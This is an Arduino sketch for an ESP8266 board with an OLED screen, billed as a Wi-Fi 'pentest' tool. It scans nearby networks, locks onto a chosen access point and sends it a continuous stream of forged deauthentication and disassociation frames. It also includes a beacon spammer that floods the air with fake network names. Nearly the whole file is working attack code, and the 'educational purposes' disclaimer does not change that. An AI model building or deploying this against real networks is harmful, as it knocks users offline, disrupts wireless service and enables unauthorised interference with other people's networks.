/*
 * ====================================================================
 *  NATSCANNER PRO v2.1 - WIFI PENTEST LOCK TARGET (PART 1)
 *  Created by: n4th4n419 | Platform: Wemos D1 Mini (ESP8266)
 *  Board Manager Required: Deauther ESP8266 Modules
 *  FOR EDUCATIONAL PURPOSES / HOME PENTEST ONLY!
 * ====================================================================
 */
#include <ESP8266WiFi.h>
#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
extern "C" 
#include "user_interface.h" 

Adafruit_SSD1306 display(128, 64, &Wire, -1);

// --- Konfigurasi Nomor GPIO Murni ---
const int PIN_UP = 14;     // D5
const int PIN_DOWN = 12;   // D6
const int PIN_SELECT = 13; // D7
const int PIN_BACK = 0;    // D3

enum MenuState { STATE_MAIN_MENU, STATE_SSID_LIST, STATE_SCANNING, STATE_WIFI_DETAIL, STATE_SYSTEM_INFO, STATE_ATTACK_REAL, STATE_BEACON_SELECT, STATE_BEACON_SPAM };
MenuState currentState = STATE_MAIN_MENU;
int mainMenuIndex = 0, currentMenuLine = 0, totalScanCount = 0, scrollOffset = 0, attackModeActive = 0, spamCountChoice = 5, currentSpamIndex = 0, targetChannel = 1, deauthPacketCount = 0, simYOffset = 0;
unsigned long lastRssiUpdate = 0, lastAttackUpdate = 0;
int32_t liveRssi = -100;

// --- FIX: Variabel Pengunci Permanen Target ---
String lockedSSID = "";
String lockedBssidStr = "";
uint8_t lockedBssidBytes[6];

uint8_t attackPacket[] = { 0xC0,0x00,0x00,0x00,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x01,0x00 };
uint8_t beaconPacket[] = { 0x80,0x00,0x00,0x00,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0x01,0x02,0x03,0x04,0x05,0x06,0x01,0x02,0x03,0x04,0x05,0x06,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x64,0x00,0x11,0x00,0x00,0x00 };

void showLoadingScreen(); void drawUI(); void handleUpButton(); void handleDownButton(); void handleSelectButton(); void handleBackButton();
ADC_MODE(ADC_VCC);

void setup() {
  Serial.begin(115200);
  Wire.begin(4, 5); 
  pinMode(PIN_UP, INPUT_PULLUP); pinMode(PIN_DOWN, INPUT_PULLUP); pinMode(PIN_SELECT, INPUT_PULLUP); pinMode(PIN_BACK, INPUT_PULLUP);
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  if(!display.begin(SSD1306_SWITCHCAPVCC, 0x3C)) { for(;;); }
  showLoadingScreen();
}

void loop() {
  if (digitalRead(PIN_UP) == LOW) { handleUpButton(); delay(200); }
  if (digitalRead(PIN_DOWN) == LOW) { handleDownButton(); delay(200); }
  if (digitalRead(PIN_SELECT) == LOW) { handleSelectButton(); delay(200); }
  if (digitalRead(PIN_BACK) == LOW) { handleBackButton(); delay(200); }

  // FIX: Update RSSI berdasarkan alamat BSSID yang sudah DIKUNCI MATI
  if (currentState == STATE_WIFI_DETAIL && millis() - lastRssiUpdate >= 1500) {
    lastRssiUpdate = millis();
    int n = WiFi.scanNetworks(false, true); 
    for (int i = 0; i < n; i++) {
      if (WiFi.BSSIDstr(i) == lockedBssidStr) { liveRssi = WiFi.RSSI(i); break; }
    }
  }
  if (currentState == STATE_ATTACK_REAL) {
    attackPacket[0] = 0xC0; attackPacket[24] = 0x01; wifi_send_pkt_freedom(attackPacket, 26, 0); delay(1);
    attackPacket[0] = 0xA0; attackPacket[24] = 0x04; wifi_send_pkt_freedom(attackPacket, 26, 0); delay(1);
    attackPacket[0] = 0xC0; attackPacket[24] = 0x08; wifi_send_pkt_freedom(attackPacket, 26, 0); delay(1);
    deauthPacketCount += 3;
  }
  if (currentState == STATE_BEACON_SPAM) {
    beaconPacket[10] = random(0, 256); beaconPacket[11] = random(0, 256); beaconPacket[12] = currentSpamIndex; 
    String fakeName = "[SPAM] NatScan_" + String(currentSpamIndex + 1);
    int ssidLen = fakeName.length(); beaconPacket[37] = ssidLen;
    for (int i = 0; i < ssidLen; i++) { beaconPacket[38 + i] = fakeName[i]; }
    int pLen = 38 + ssidLen;
    beaconPacket[pLen] = 0x03; beaconPacket[pLen+1] = 0x01; beaconPacket[pLen+2] = random(1, 14); pLen += 3;
    wifi_send_pkt_freedom(beaconPacket, pLen, 0); delay(4); 
    currentSpamIndex = (currentSpamIndex + 1) % spamCountChoice; 
  }
  drawUI();
}
void showLoadingScreen() {
  for (int p = 0; p <= 100; p += 5) {
    display.clearDisplay(); display.drawRoundRect(0, 0, 128, 64, 4, 1);
    display.setTextSize(1); display.setTextColor(1); display.setCursor(32, 14); display.print("NATSCANNER");
    display.setCursor(16, 28); display.print("WIFI PENTEST TOOL");
    display.drawRect(14, 44, 100, 8, 1); display.fillRect(16, 46, (p * 96) / 100, 4, 1); display.display(); delay(20);
  }
  for (int i = 0; i < 3; i++) {
    display.clearDisplay(); display.fillRect(0, 0, 128, 64, 1); display.setTextColor(0); display.setCursor(32, 18); display.print("NATSCANNER");
    display.drawLine(20, 0, 45, 15, 0); display.drawLine(45, 15, 35, 30, 0); display.drawLine(35, 30, 60, 64, 0); display.display(); delay(40); 
    display.clearDisplay(); display.setTextColor(1); display.setCursor(32, 14); display.print("NATSCANNER");
    display.drawLine(90, 0, 80, 20, 1); display.drawLine(80, 20, 105, 35, 1); display.drawLine(105, 35, 95, 64, 1); display.display(); delay(50);
  }
  display.clearDisplay(); display.setCursor(32, 14); display.print("NATSCANNER");
  display.setCursor(26, 28); display.print("BY N4TH4N419"); display.setCursor(26, 42); display.print("SYSTEM READY."); display.display(); delay(1000); 
}

void drawUI() {
  display.clearDisplay(); display.setTextSize(1); display.setTextColor(1);
  switch (currentState) {
    case STATE_MAIN_MENU:
      display.setCursor(4, 2); display.print("NATSCANNER MENU"); display.drawFastHLine(0, 11, 128, 1);
      if (mainMenuIndex == 0) { display.fillRect(2, 14, 124, 11, 1); display.setTextColor(0); } else { display.setTextColor(1); }
      display.setCursor(6, 16); display.print("> OPEN SSID LIST");
      if (mainMenuIndex == 1) { display.fillRect(2, 26, 124, 11, 1); display.setTextColor(0); } else { display.setTextColor(1); }
      display.setCursor(6, 28); display.print("> LAUNCH DEAUTH");
      if (mainMenuIndex == 2) { display.fillRect(2, 38, 124, 11, 1); display.setTextColor(0); } else { display.setTextColor(1); }
      display.setCursor(6, 40); display.print("> BEACON SPAMMER");
      if (mainMenuIndex == 3) { display.fillRect(2, 50, 124, 11, 1); display.setTextColor(0); } else { display.setTextColor(1); }
      display.setCursor(6, 52); display.print("> SYSTEM INFO");
      break;
    case STATE_SSID_LIST:
      display.setCursor(4, 2); display.print(attackModeActive == 1 ? "CHOOSE DEAUTH AP" : "SELECT TARGET AP"); display.drawFastHLine(0, 12, 128, 1);
      for (int i = 0; i < 4; i++) {
        int idx = scrollOffset + i; if (idx > totalScanCount) break; int y = 16 + (i * 12);
        if (idx == currentMenuLine) { display.fillRect(0, y - 2, 128, 12, 1); display.setTextColor(0); } else { display.setTextColor(1); }
        if (idx == 0) { display.setCursor(4, y); display.print("[!] SCAN SSID [!]"); }
        else {
          String ssid = WiFi.SSID(idx - 1); if (ssid.length() == 0) ssid = "<Hidden>"; if (ssid.length() > 11) ssid = ssid.substring(0, 9) + ".."; 
          display.setCursor(4, y); display.printf("%02d.%s(%ddB)", idx, ssid.c_str(), WiFi.RSSI(idx - 1));
        }
      }
      break;
    case STATE_SCANNING:
      display.setCursor(38, 20); display.print("SCANNING"); display.setCursor(38, 34); display.print("NETWORKS");
      if ((millis() / 300) % 3 == 0) display.print("."); else if ((millis() / 300) % 3 == 1) display.print(".."); else display.print("...");
      break;
    case STATE_WIFI_DETAIL:
      display.setCursor(4, 2); display.print("TARGET PARAMETERS"); display.drawFastHLine(0, 12, 128, 1);
      display.setCursor(4, 18); display.print("SSID: "); display.print(lockedSSID.substring(0, 14)); // FIX: Menampilkan nama hasil KUNCIAN
      display.setCursor(4, 30); display.print("RSSI: "); display.print(liveRssi); display.print(" dBm");
      display.setCursor(4, 38); display.print(attackModeActive == 1 ? "[SELECT] -> EXEC DEAUTH" : "[BACK] To Main Menu");
      display.drawRect(4, 48, 120, 12, 1); display.fillRect(6, 50, constrain(map(liveRssi, -100, -40, 0, 120), 0, 120), 8, 1);
      break;
    case STATE_ATTACK_REAL:
      display.setCursor(4, 2); display.print("DEAUTH ACTIVE"); display.drawFastHLine(0, 12, 128, 1);
      display.setCursor(4, 18); display.print("Target : "); display.print(lockedSSID.substring(0, 10));
      display.setCursor(4, 28); display.print("Sent   : "); display.print(deauthPacketCount); display.print(" Pkts");
      display.setCursor(4, 40); display.print("Status : DEAUTHING..."); display.setCursor(4, 54); display.print("[BACK] To Abort Attack");
      break;
    case STATE_BEACON_SELECT:
      display.setCursor(4, 2); display.print("BEACON QUANTITY"); display.drawFastHLine(0, 12, 128, 1); display.setCursor(4, 20); display.print("SSID Count: ");
      display.setTextSize(2); display.setCursor(44, 34); display.print(spamCountChoice); display.setTextSize(1); display.setCursor(4, 54); display.print("UP/DN: Adjust  SEL:Spam");
      break;
    case STATE_BEACON_SPAM:
      display.setCursor(4, 2); display.print("BEACON SPAMMING..."); display.drawFastHLine(0, 12, 128, 1);
      if (millis() - lastAttackUpdate > 300) { lastAttackUpdate = millis(); simYOffset = (simYOffset + 1) % 4; }
      display.setCursor(4, 16); display.print(simYOffset == 0 ? "> FLOODING AIR..." : "  FLOODING AIR...");
      display.setCursor(4, 26); display.print("SSID Total : "); display.print(spamCountChoice); display.print(" APs");
      display.setCursor(4, 38); display.print("Status     : ACTIVE [!]"); display.setCursor(4, 52); display.print("[BACK] To Stop Spam");
      break;
    case STATE_SYSTEM_INFO:
      display.setCursor(4, 2); display.print("SYSTEM DIAGNOSTIC"); display.drawFastHLine(0, 12, 128, 1);
      display.setCursor(4, 16); display.print("CPU Freq : "); display.print(ESP.getCpuFreqMHz()); display.print(" MHz");
      display.setCursor(4, 28); display.print("Free RAM : "); display.print(ESP.getFreeHeap() / 1024); display.print(" KB");
      display.setCursor(4, 40); display.print("Voltage  : "); display.print((float)ESP.getVcc() / 1024.0, 2); display.print(" V");
      display.setCursor(4, 54); display.print("[BACK] To Main Menu");
      break;
  }
  display.display();
}

void handleUpButton() {
  if (currentState == STATE_MAIN_MENU && mainMenuIndex > 0) mainMenuIndex--;
  else if (currentState == STATE_SSID_LIST && currentMenuLine > 0) { currentMenuLine--; if (currentMenuLine < scrollOffset) scrollOffset = currentMenuLine; }
  else if (currentState == STATE_BEACON_SELECT && spamCountChoice < 20) spamCountChoice++;
}

void handleDownButton() {
  if (currentState == STATE_MAIN_MENU && mainMenuIndex < 3) mainMenuIndex++;
  else if (currentState == STATE_SSID_LIST && currentMenuLine < totalScanCount) { currentMenuLine++; if (currentMenuLine >= scrollOffset + 4) scrollOffset = currentMenuLine - 3; }
  else if (currentState == STATE_BEACON_SELECT && spamCountChoice > 1) spamCountChoice--;
}

void handleSelectButton() {
  if (currentState == STATE_MAIN_MENU) {
    if (mainMenuIndex == 0) { attackModeActive = 0; currentState = STATE_SSID_LIST; currentMenuLine = 0; scrollOffset = 0; } 
    else if (mainMenuIndex == 1) { attackModeActive = 1; currentState = STATE_SSID_LIST; currentMenuLine = 0; scrollOffset = 0; } 
    else if (mainMenuIndex == 2) { currentState = STATE_BEACON_SELECT; }
    else if (mainMenuIndex == 3) { currentState = STATE_SYSTEM_INFO; }
  } 
  else if (currentState == STATE_SSID_LIST) {
    if (currentMenuLine == 0) { currentState = STATE_SCANNING; drawUI(); totalScanCount = WiFi.scanNetworks(); currentState = STATE_SSID_LIST; currentMenuLine = 0; scrollOffset = 0; } 
    else if (totalScanCount > 0) { 
      // FIX: Ambil data target sekarang dan KUNCI di memori permanen agar tidak tertukar saat background scan
      int targetIdx = currentMenuLine - 1;
      lockedSSID = WiFi.SSID(targetIdx);
      lockedBssidStr = WiFi.BSSIDstr(targetIdx);
      targetChannel = WiFi.channel(targetIdx);
      uint8_t* rawBssid = WiFi.BSSID(targetIdx);
      for(int i=0; i<6; i++) { lockedBssidBytes[i] = rawBssid[i]; }
      
      liveRssi = WiFi.RSSI(targetIdx); 
      lastRssiUpdate = millis(); 
      currentState = STATE_WIFI_DETAIL; 
    }
  }
  else if (currentState == STATE_BEACON_SELECT) { currentState = STATE_BEACON_SPAM; wifi_set_opmode(STATION_MODE); wifi_promiscuous_enable(1); currentSpamIndex = 0; }
  else if (currentState == STATE_WIFI_DETAIL && attackModeActive == 1) {
    // FIX: Menggunakan data alamat bssid kuncian yang valid 
    for (int i = 0; i < 6; i++) { attackPacket[4 + i] = 0xFF; attackPacket[10 + i] = lockedBssidBytes[i]; attackPacket[16 + i] = lockedBssidBytes[i]; }
    wifi_set_opmode(STATION_MODE); wifi_promiscuous_enable(1); wifi_set_channel(targetChannel);
    deauthPacketCount = 0; currentState = STATE_ATTACK_REAL;
  }
}

void handleBackButton() {
  if (currentState == STATE_ATTACK_REAL || currentState == STATE_BEACON_SPAM) { wifi_promiscuous_enable(0); WiFi.mode(WIFI_STA); WiFi.disconnect(); }
  if (currentState == STATE_ATTACK_REAL) { currentState = STATE_WIFI_DETAIL; }
  else if (currentState == STATE_BEACON_SELECT) { currentState = STATE_MAIN_MENU; }
  else if (currentState == STATE_SSID_LIST || currentState == STATE_SYSTEM_INFO || currentState == STATE_BEACON_SPAM) { currentState = STATE_MAIN_MENU; WiFi.scanDelete(); totalScanCount = 0; attackModeActive = 0; } 
  else if (currentState == STATE_WIFI_DETAIL) { currentState = STATE_SSID_LIST; }
}